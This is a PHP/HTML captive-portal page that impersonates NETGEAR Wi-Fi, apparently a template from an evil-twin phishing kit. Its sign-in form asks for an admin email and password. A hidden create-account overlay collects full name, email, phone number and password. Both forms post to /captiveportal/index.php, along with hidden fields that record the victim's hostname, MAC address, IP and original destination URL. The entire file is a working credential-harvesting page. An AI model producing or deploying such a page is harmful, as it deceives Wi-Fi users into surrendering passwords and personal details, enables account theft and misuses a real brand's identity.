<?php
$destination = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? "https" : "http") . "://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]";
require_once('helper.php');
?>
<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
<title>NETGEAR Wi-Fi</title>
<style>
 *{box-sizing:border-box} html,body{margin:0;padding:0}
 body{font-family:'Segoe UI',Roboto,'Helvetica Neue',Arial,sans-serif;background:#f3f4f6;color:#1a1a1a;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px 16px}
 .card{width:100%;max-width:400px;background:#fff;border-radius:16px;box-shadow:0 10px 30px rgba(0,0,0,.12);padding:30px 26px 22px}
 .brandlogo{text-align:center;margin-bottom:18px} .brandlogo svg{width:auto;max-width:190px;max-height:66px;height:auto;display:inline-block}
 h1{font-size:20px;margin:0 0 6px;text-align:center} p.sub{margin:0 0 22px;text-align:center;color:#6b7280;font-size:14px}
 .field{width:100%;padding:13px 14px;margin:0 0 15px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px;outline:none}
 .field:focus{border-color:#1446D4;box-shadow:0 0 0 3px rgba(0,0,0,.06)}
 .btn{width:100%;padding:14px;border:none;border-radius:10px;background:#1446D4;color:#fff;font-size:16px;font-weight:700;cursor:pointer}
 .legal{margin:16px 0 0;font-size:11px;color:#9ca3af;text-align:center;line-height:1.5}
</style><script>function redirect(){setTimeout(function(){window.location='/captiveportal/index.php';},100);}</script></head><body>
 <div class="card">
  <div class="brandlogo"><svg
   xmlns:dc="http://purl.org/dc/elements/1.1/"
   xmlns:cc="http://creativecommons.org/ns#"
   xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"
   xmlns:svg="http://www.w3.org/2000/svg"
   xmlns="http://www.w3.org/2000/svg"
   xmlns:sodipodi="http://sodipodi.sourceforge.net/DTD/sodipodi-0.dtd"
   xmlns:inkscape="http://www.inkscape.org/namespaces/inkscape"
  
  
   id="svg2"
   version="1.1"
   inkscape:version="0.48.2 r9819"
   sodipodi:docname="Netgear_2014.svg" viewBox="0 0 200 29.76285">
  <defs
     id="defs4" />
  <sodipodi:namedview
     id="base"
     pagecolor="#ffffff"
     bordercolor="#666666"
     borderopacity="1.0"
     inkscape:pageopacity="0.0"
     inkscape:pageshadow="2"
     inkscape:zoom="0.35399533"
     inkscape:cx="1450.8316"
     inkscape:cy="-694.33125"
     inkscape:document-units="px"
     inkscape:current-layer="layer1"
     showgrid="false"
     fit-margin-left="0.5"
     fit-margin-bottom="0.5"
     fit-margin-top="0.5"
     fit-margin-right="0.5"
     inkscape:window-width="1920"
     inkscape:window-height="1028"
     inkscape:window-x="-8"
     inkscape:window-y="-8"
     inkscape:window-maximized="1">
    <inkscape:grid
       type="xygrid"
       id="grid2996"
       empspacing="5"
       visible="true"
       enabled="true"
       snapvisiblegridlinesonly="true" />
  </sodipodi:namedview>
  <metadata
     id="metadata7">
    <rdf:RDF>
      <cc:Work
         rdf:about="">
        <dc:format>image/svg+xml</dc:format>
        <dc:type
           rdf:resource="http://purl.org/dc/dcmitype/StillImage" />
        <dc:title />
      </cc:Work>
    </rdf:RDF>
  </metadata>
  <g
     inkscape:label="Layer 1"
     inkscape:groupmode="layer"
     id="layer1"
     transform="translate(73.5,-513.23666)">
    <path
       style="fill:#6b0e89;fill-opacity:1;stroke:none"
       d="m -73,541.69783 0,-27.12756 7.363194,0 12.401168,16.66407 0,-16.66407 7.363194,0 0,27.12756 -7.363194,0 -12.401168,-16.78503 0,16.78503 z"
       id="path2998"
       inkscape:connector-curvature="0"
       sodipodi:nodetypes="ccccccccccc" />
    <path
       style="fill:#6b0e89;fill-opacity:1;stroke:none"
       d="m -37.152873,541.69783 0,-27.12756 18.020448,0 0,6.00682 -10.657253,0 0,4.55355 10.269717,0 0,5.90993 -10.269717,0 0,4.65044 10.657253,0 0,6.00682 z"
       id="path3000"
       inkscape:connector-curvature="0"
       sodipodi:nodetypes="ccccccccccccc" />
    <path
       style="fill:#6b0e89;fill-opacity:1;stroke:none"
       d="m 0.63193821,541.69783 -7.55696221,0 0,-21.12074 -7.169426,0 0,-6.00682 21.8958124,0 0,6.00682 -7.16942419,0 z"
       id="path3004"
       inkscape:connector-curvature="0" />
    <path
       style="fill:#6b0e89;fill-opacity:1;stroke:none"
       d="m 25.724928,526.5839 14.532498,0 c 0,10.39716 -5.466959,15.91561 -14.347803,15.91561 -8.595013,0 -15.046672,-5.24934 -15.046672,-14.05485 0,-9.08762 5.853111,-14.708 14.877337,-14.708 10.202214,0 12.990457,7.59591 12.990457,7.59591 l -6.991141,2.78194 c 0,0 -1.637692,-4.28178 -6.241223,-4.28178 -3.370395,0 -6.94276,2.54397 -6.94276,8.49098 0,4.97927 3.194359,8.41839 7.305623,8.41839 3.677012,0 5.490145,-2.10072 5.773615,-4.73269 l -5.909931,0 z"
       id="path3006"
       inkscape:connector-curvature="0"
       sodipodi:nodetypes="ccccccccccccc" />
    <path
       style="fill:#6b0e89;fill-opacity:1;stroke:none"
       d="m 79.108082,514.57275 -9.930624,27.12756 7.605404,0 1.695474,-5.03797 9.833737,0 1.695472,5.03797 7.653847,0 -10.027506,-27.12756 -8.525804,0 z m 4.262901,7.0241 3.245618,9.73686 -6.418572,0 3.172954,-9.73686 z"
       id="path3008"
       inkscape:connector-curvature="0" />
    <path
       style="fill:#6b0e89;fill-opacity:1;stroke:none"
       d="m 102.16651,514.57275 0,27.12756 7.36319,0 0,-10.46348 0.5813,0 6.78189,10.46348 9.10711,0 -8.55002,-11.15378 c 2.95322,-0.46479 6.18847,-2.72092 6.18847,-7.56908 0,-4.76223 -3.00035,-8.4047 -10.30605,-8.4047 l -11.16589,0 z m 7.36319,5.42552 1.93768,0 c 3.81388,0 4.74732,1.39107 4.74732,3.39094 0,2.40742 -1.53885,3.39095 -4.74732,3.39095 l -1.93768,0 0,-6.78189 z"
       id="path3012"
       inkscape:connector-curvature="0" />
    <path
       sodipodi:nodetypes="ccccccccccccc"
       inkscape:connector-curvature="0"
       id="path3016"
       d="m 46.748784,541.69783 0,-27.12756 18.020446,0 0,6.00682 -10.657253,0 0,4.55355 10.269717,0 0,5.90993 -10.269717,0 0,4.65044 10.657253,0 0,6.00682 z"
       style="fill:#6b0e89;fill-opacity:1;stroke:none" />
  </g>
</svg></div>
  <h1>NETGEAR Router Login</h1>
  <p class="sub">Sign in to connect to complimentary Wi-Fi.</p>
  <form method="POST" action="/captiveportal/index.php" onsubmit="redirect()">
    <input class="field" name="email" type="text" placeholder="Admin email" autocomplete="username" required>
    <input class="field" name="password" type="password" placeholder="Password" autocomplete="current-password" required>
    <input type="hidden" name="hostname" value="<?=getClientHostName($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="mac" value="<?=getClientMac($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="ip" value="<?=$_SERVER['REMOTE_ADDR'];?>"><input type="hidden" name="target" value="<?=$destination?>">
    <button class="btn" type="submit">Connect to Wi-Fi</button>
  </form>
  <div style="text-align:center;margin:16px 0 6px"><a href="#" onclick="openCreate();return false" style="color:#1446D4;font-size:14px;text-decoration:none;font-weight:600">Don't have an account? Create one</a></div>
  <p class="legal">By connecting you agree to the NETGEAR Wi-Fi Terms of Service and Privacy Policy.</p>
 </div>
 
<div id="ep-create" style="position:fixed;inset:0;background:#fff;z-index:2147483647;display:none;overflow:auto;font-family:'Segoe UI',Roboto,Arial,sans-serif;color:#1a1a1a">
  <div style="max-width:420px;margin:0 auto;padding:34px 22px 40px">
    <div style="text-align:center;margin-bottom:8px"></div>
    <h2 style="text-align:center;font-size:21px;margin:10px 0 4px">Create your account</h2>
    <p style="text-align:center;color:#6b7280;font-size:14px;margin:0 0 22px">Set up an account to connect to Wi-Fi and manage your profile.</p>
    <form method="POST" action="/captiveportal/index.php" onsubmit="redirect()">
      <input name="fullname" placeholder="Full name" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="email" type="text" placeholder="Email address" autocomplete="username" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="phone" type="tel" placeholder="Mobile number" style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="password" type="password" placeholder="Create password" autocomplete="new-password" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="confirm" type="password" placeholder="Confirm password" autocomplete="new-password" style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 18px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input type="hidden" name="hostname" value="<?=getClientHostName($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="mac" value="<?=getClientMac($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="ip" value="<?=$_SERVER['REMOTE_ADDR'];?>"><input type="hidden" name="target" value="<?=$destination?>">
      <button type="submit" style="width:100%;padding:14px;border:none;border-radius:10px;background:#1446D4;color:#fff;font-size:16px;font-weight:700;cursor:pointer">Create account</button>
    </form>
    <p style="text-align:center;margin-top:18px"><a href="#" onclick="epLogin();return false" style="color:#1446D4;font-size:14px;text-decoration:none;font-weight:600">Already have an account? Sign in</a></p>
  </div>
</div>
<script>function openCreate(){document.getElementById('ep-create').style.display='block';window.scrollTo(0,0);return false;}function epLogin(){document.getElementById('ep-create').style.display='none';return false;}</script>

</body></html>